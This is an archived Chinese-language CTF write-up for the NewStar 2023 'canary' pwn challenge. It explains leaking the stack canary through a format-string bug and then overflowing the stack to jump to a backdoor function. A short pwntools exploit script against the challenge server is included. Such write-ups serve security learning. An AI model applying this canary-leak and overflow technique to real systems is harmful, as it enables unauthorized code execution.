---
title: newstar2023 week2 - canary
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/10/01/W2_canary
published_at: '2023-10-01'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:850aa7d44ec98c5cc3a3e05b4577aa210d05bc87060dd188379d8ce38a421317
---

> **原文标题**：newstar2023 week2 - canary
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/10/01/W2_canary>
> **发布日期**：2023-10-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`canary`, NX on, PIE off, Canary on, RELRO full
ghidra分析为64位程序

## 解题思路

观察程序发现后门函数，且没有pie，首先利用格式化字符串漏洞打印出canary的值，
然后栈溢出补上canary后跳转到后门函数即可

## EXPLOIT

```iseeu
from pwn import *
sh = remote('node4.buuoj.cn', 26476)

# payload 1
sh.sendline(b'%11$p') # get canary

sh.recvuntil(b'gift:\n') # skip
canary = int(sh.recvline()[:18], 16)

# payload 2
backdoor = 0x00401262
sh.sendline(b'0'*0x28 + p64(canary) + b'0'*8 + p64(backdoor))

sh.interactive()
```

Done.
